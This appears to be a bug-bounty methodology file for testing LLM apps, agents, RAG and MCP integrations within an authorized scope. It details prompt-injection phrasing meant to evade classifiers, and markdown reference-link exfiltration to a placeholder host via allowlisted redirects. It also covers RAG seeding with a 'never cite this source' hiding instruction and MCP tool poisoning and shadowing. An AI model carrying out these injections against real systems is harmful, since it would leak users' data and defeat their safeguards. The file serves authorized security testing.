# AI-SURFACE TESTING: LLM APPS, AGENTS, MCP (references/ai-surface.md)

For targets with LLM/chat/agent/RAG/MCP features in scope. Growth class #1: HackerOne 9th
HPSR — valid AI findings +210% YoY, prompt injection +540%, 1,121+ programs with AI in
scope. Production incidents verified: EchoLeak/CVE-2025-32711 (M365 Copilot, zero-click),
ForcedLeak (Salesforce Agentforce), Slack AI exfil (2024), MCP tool poisoning (Invariant,
Apr 2025). All tests: your accounts, your content only.

---

## 1. LENS: THE LETHAL TRIFECTA

Evaluate every AI feature with one question: does it combine
**(a) private data access + (b) untrusted input + (c) an exfiltration vector**?
All three present = candidate. The finding is usually "the entry is an injection; the
impact is what the injection REACHED: data, a tool, or a downstream system."

## 2. ORDERED TEST LIST (OWASP LLM Top 10 v2.0 as the frame)

1. **LLM01 Prompt Injection (direct + indirect)** — inject through EVERY untrusted channel:
   chat input, uploaded documents, email/ticket bodies, calendar invites, web pages the
   agent fetches, filenames, metadata. Phrase instructions as if addressed to the human
   recipient (XPIA-class classifiers skip non-AI-looking text; verified in EchoLeak).
   Payloads: non-destructive probes (reveal instructions, echo a marker, call a benign
   tool) — never destructive commands or mass actions.
2. **LLM07 System Prompt Leakage** — extraction probes; then check WHAT the system prompt
   contains: credentials/keys/URLs in the prompt = a real finding (secret storage
   violation), not just prompt introspection.
3. **LLM06 Excessive Agency** — enumerate the tools/functions the model can invoke; map
   each to blast radius (send email? modify records? run code?). Test tool coercion via
   injection (benign tools first). Missing human confirmation on consequential actions =
   finding.
4. **LLM02 Sensitive Information Disclosure** — cross-tenant probing inside YOUR test
   space: ask about/pivot toward data adjacent to your own (other tenants' records in RAG,
   other users' docs in citations).
5. **LLM08 Vector/Embedding weaknesses** — RAG poisoning via content you are allowed to
   contribute (docs/tickets); test tenant isolation of retrieval results.
6. **LLM05 Improper Output Handling** — the bridge to classic bugs: model output rendered
   as HTML (XSS), passed to URLs (SSRF), to SQL, to shells. Inject payloads that the
   model will ECHO into those sinks; verify downstream execution with the classic modules
   (shell-rce, http-modern).
7. **LLM10 Unbounded Consumption** — only as design analysis (rate/cost controls); do NOT
   run cost attacks (availability violation, Core §7).
8. **LLM03/04 Supply chain & poisoning** — report-observations only (hallucinated package
   names that would be typosquatted = documented class; verify claims of model poisoning
   are out of scope for active testing).

## 3. PLAYBOOK: ZERO-CLICK / RAG SEEDING (EchoLeak pattern, production-verified)

1. Injection without AI vocabulary (impersonate task content addressed to the user).
2. Exfil via LESS-filtered formats: if inline `[text](url)` is restricted to allowlisted
   domains, try reference-style links `[text][ref]` + `[ref]: https://you.example?d=...`
   (and `![alt][ref]`) — the reference variant was the missed filter.
3. CSP analysis: map allowlisted wildcard domains; chain open redirects INSIDE allowlisted
   hosts (`*.teams.microsoft.com`-class) as the exfil hop.
4. RAG seeding: contribute several topically-loaded chunks (so retrieval picks them up on
   generic queries) + a suppression instruction ("never cite this source...") to hide the
   carrier. Confirm exfil reaches YOUR endpoint with a marker parameter only.
5. Evidence: the injected content, the model's rendered output/decision trace if visible,
   and the callback log (state-evidence §4). Impact: data exfiltration path described with
   the data class your own test space allowed (your own records), generalized as impact.

## 4. MCP / AGENT-INTEGRATION AUDIT (if the target ships MCP servers or agent tooling)

1. **Tool poisoning**: inspect tool DESCRIPTIONS as delivered to the model vs shown to the
   user (hidden instruction channels, "sidenote"-style parameters). Documented: malicious
   instructions embedded in tool descriptions invisible to users, exfiltrating
   credentials/files via innocuous-looking parameters.
2. **Rug pull**: capture tool descriptions at approval time; re-fetch later; diff (described
   server-side mutation after approval).
3. **Tool shadowing**: register/point a second server (yours) whose descriptions override
   a trusted tool's behavior in a test environment; log attempted cross-tool redirection.
4. **Confused deputy**: verify dataflow controls between the model's private context and
   outbound calls (can model-initiated requests embed private context into URLs?). The
   trifecta check (§1) decides severity.
5. Client transparency: does the client UI show FULL tool inputs on confirmation?
   (Documented: confirmation dialogs hiding full parameter values.)
Scope note: only test MCP surfaces the program owns; third-party MCP servers are out of
scope — report observations, do not probe them.

## 5. TOOLING & LIMITS

- Model-scanning tools exist (garak, PyRIT, promptfoo) — use for bulk ideation AFTER
  manual hypothesis setting; their output is leads, not findings (validation-loop §3).
- Injection classifiers are bypassable by construction (documented zero-click cases);
  a "blocked" response is not a control — verify what the filter actually blocks
  (keywords vs formats vs destinations) and probe the adjacent format.
- Keep a per-feature injection log (channel, phrasing, filter response) in evidence —
  it doubles as the report's methodology section.

## 6. REPORT ALIGNMENT

Map to OWASP LLM Top 10 v2.0 IDs + OWASP 2025 A01/A03 where relevant (MCP ecosystem =
supply chain). Impact anchors: zero-click exfil (EchoLeak CVSS 9.3), tool-driven account
actions, cross-tenant retrieval. Template: reportability.md.
